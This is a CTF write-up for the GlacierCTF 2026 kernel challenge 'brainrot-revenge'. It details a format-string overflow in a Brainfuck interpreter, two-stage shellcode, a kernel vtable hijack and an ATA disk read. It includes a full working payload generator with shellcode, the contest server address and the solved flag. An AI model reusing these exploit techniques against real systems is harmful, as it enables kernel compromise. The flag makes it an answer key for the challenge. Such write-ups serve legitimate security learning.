# brainrot-revenge

**GlacierCTF 2026**

**Category:** Pwn / Kernel  
**Challenge:** brainrot-revenge

### Overview

The challenge runs a Brainfuck interpreter inside SWEB, a small x86-64 teaching operating system. Its input file is copied into the guest's `/usr` filesystem before boot. The flag is not returned by the normal interpreter: it is stored on the third ATA partition, exposed by the kernel as `idea2`.

My exploitation path was:

```text
Brainfuck input file
    → printf format-string overflow
    → first-stage shellcode replaces /usr/prog
    → child process reaches a corrupted virtual call
    → execute injected bytes in kernel heap
    → ATA PIO read of LBA 0x1ad30
    → write sector bytes to QEMU debugcon
    → recover the flag
```

### Finding the vulnerable output path

The interpreter collects output in a fixed-size buffer and passes it directly to `printf`:

```c
outbuf[out_pos] = '\0';
printf(outbuf);
```

Because the output buffer is passed directly to `printf`, I could turn Brainfuck output into a format string. I used `%255p%113p` to extend the formatted output into the saved return address, then placed the low six bytes of `0x7fffffffff40` in the overwrite position. This redirected execution to my first-stage shellcode on the user stack.

The guest's `filebuf` was mapped at `0x8006100`. I found that bytes following the initial 143-byte Brainfuck input remained in this buffer even though the interpreter only parsed the program line and the following input line. I used those remaining bytes to stage the next payload.

### Two-stage execution

In the first stage, I opened `/usr/prog` for writing and copied 479 bytes from `filebuf + 143` over the program file. The shellcode then closed the file, created another `/usr/shell.sweb` process, and exited. The new process loaded the replacement program.

The child stage filled a kernel path buffer with a long pathname, then copied a crafted `0x150`-byte template over its beginning. That copy reached the child's kernel object. I set the allocator marker and list pointers to values that kept the object usable long enough for the next virtual call, while replacing its vtable pointer with an address inside the copied template.

The decisive call occurred in `Syscall::exit`, when the kernel invoked the current thread's virtual `kill` method. My fake table redirected that indirect call to code embedded in the copied kernel-heap region. I confirmed the call target and an execution marker with GDB locally, then observed the ATA routine execute and return the flag remotely.

### Reading the flag sector

I identified the kernel's disk devices as `idea`, `idea0`, `idea1`, and `idea2`, with `idea2` assigned device number 3. The MBR placed the third partition at LBA `109872` (`0x1ad30`), giving me the sector address to read.

I used an ATA PIO LBA28 read to retrieve one 512-byte sector. The injected kernel code:

1. Select the drive and write the sector count and LBA bytes to ports `0x1f2`–`0x1f6`.
2. Send the read-sector command `0x20` to port `0x1f7`.
3. Poll the status register until the device reports data ready.
4. Read 256 words from port `0x1f0` into a stack buffer.
5. Send the 512 bytes to debug port `0xe9`, which the challenge's QEMU configuration forwards to the network connection.

The third partition in my local handout image was zero-filled. That let me validate execution and the transfer path, but not recover the real flag. On the remote instance, I observed the `BBBB` and `CCCC` markers around the sector read, followed by:

```text
gctf{p34k_br4inr0t_4ch13v3d_ad4f508fe}
```

### Exploit flow

1. I generated the 622-byte payload and checked its SHA-256.
2. I connected to `challs.glacierctf.com:13371` and completed the connection-specific Hashcash proof of work.
3. At the `program>` prompt, I submitted the base64-encoded payload.
4. I inspected the debug-console output, recovered the flag, and submitted it successfully.

### Complete payload generator

I used the following Python generator to construct the two-stage Brainfuck payload and print its base64 representation. It generates the exact 622-byte input, including the kernel-heap template, but leaves the connection-specific Hashcash step to be completed separately. To reproduce the generation step, save the script as `make_payload.py` and run `python3 make_payload.py` on Kali; the printed `base64:` value is the input for the service's `program>` prompt.

```python
import base64
import hashlib
import struct

PARENT = bytes.fromhex("""
48 83 ec 70 48 83 ec 70 31 c0 b0 67 50
48 b8 2f 75 73 72 2f 70 72 6f 50
48 89 e3 31 c9 b1 02 31 c0 b0 05 cd 80
89 c3 b9 8f 61 01 08 0f ba f1 10
66 ba df 01 31 c0 b0 04 cd 80
31 c0 b0 06 cd 80
48 b8 6c 6c 2e 73 77 65 62 41
48 c1 e0 08 48 c1 e8 08 50
48 b8 2f 75 73 72 2f 73 68 65 50
48 89 e3 31 c9 31 c0 b0 bf cd 80
31 db 31 c0 ff c0 cd 80
""")

CHILD = bytes.fromhex("""
bb 40 e5 01 08 48 89 df
31 c9 66 b9 70 1d b0 41 f3 aa 31 c0 aa
be 8f 61 01 08 0f ba f6 10
48 8d 7b 48 66 b9 50 01 f3 a4
31 c9 ff c1 31 c0 b0 05 cd 80
31 db 31 c0 ff c0 cd 80
""")

def make_bf(code):
    assert len(code) <= 120
    assert not any(x in code for x in (0, 10, 37))
    fmt = b"%255p%113p"
    out = b",[.,]\n" + fmt + code
    out += b"A" * (120 - len(code))
    out += (0x7fffffffff40).to_bytes(8, "little")[:6] + b"\n"
    assert len(out) == 143
    return out

body = bytearray()
def emit(h):
    body.extend(bytes.fromhex(h))
def outb(port, value):
    emit(f"66 ba {port & 255:02x} {port >> 8:02x} b0 {value:02x} ee")

emit("fa 48 81 ec 00 03 00 00 48 89 e7")
for _ in range(4):
    outb(0xe9, ord("B"))
for port, value in ((0x1f6, 0xe0), (0x1f2, 1), (0x1f3, 0x30),
                    (0x1f4, 0xad), (0x1f5, 1), (0x1f6, 0xe0),
                    (0x1f7, 0x20)):
    outb(port, value)
poll = len(body)
emit("ec a8 80 75 00 a8 08 74 00")
body[poll + 4] = (poll - (poll + 5)) & 0xff
body[poll + 8] = (poll - (poll + 9)) & 0xff
emit("66 ba f0 01 b9 00 01 00 00 66 f3 6d")
for _ in range(4):
    outb(0xe9, ord("C"))
emit("48 89 e6 66 ba e9 00 b9 00 02 00 00")
loop = len(body)
emit("ac ee e2 00 eb fe")
body[loop + 3] = (loop - (loop + 4)) & 0xff
body = bytes(body)

header = 0xffffffff80188180
code_addr = header + 0x68
body_addr = code_addr + 35

def decode_stub(key):
    return (b"\x48\xbe" + struct.pack("<Q", body_addr) +
            b"\x31\xc9\xb1" + bytes([len(body)]) +
            b"\x80\x36" + bytes([key]) + b"\x48\xff\xc6\xe2\xf8" +
            b"\x48\xb8" + struct.pack("<Q", body_addr) + b"\xff\xe0\x90")

bad = {0, 10, 37, 47}
for key in range(1, 256):
    stub = decode_stub(key)
    encoded = bytes(x ^ key for x in body)
    if not any(x in bad for x in stub + encoded):
        break
else:
    raise RuntimeError("no usable XOR key")

template = bytearray(b"A" * 0x150)
fields = {
    0x00: 0xdeadbeef80188180,
    0x08: 0xffffffff8018a260,
    0x10: 0xffffffff80187a60,
    0x20: 0xffffffff8010a216,
    0x28: 0xffffffff80185550,
    0x30: 0x41414141810120a0,
    0x48: code_addr,
    0x50: header + 0x38,
    0x58: 0x414141415eb55f7d,
}
for off, value in fields.items():
    template[off:off + 8] = struct.pack("<Q", value)
template[0x68:0x68 + len(stub + encoded)] = stub + encoded
assert not any(x in bad for x in template)

payload = make_bf(PARENT) + make_bf(CHILD) + template
assert len(payload) == 622
digest = hashlib.sha256(payload).hexdigest()
assert digest == "8c7bbe65ccdd1dd1a22d5d4a734464f859e4d7a8a0f7b5d08c64758c94b789f1"
print("bytes:", len(payload))
print("sha256:", digest)
print("base64:", base64.b64encode(payload).decode())
```

### Flag

```text
gctf{p34k_br4inr0t_4ch13v3d_ad4f508fe}
```

### Takeaway

Brainrot-revenge went beyond a format-string exploit in a Brainfuck interpreter. The first overwrite gave me userland execution, but reaching the flag required a second stage: replacing the program, corrupting a kernel object, and redirecting a virtual call into injected kernel-heap code. The key lesson was that local validation of control flow did not require the real flag data. Once the two-stage chain worked, an ATA PIO read against the remote disk recovered the sector that the local handout left empty.
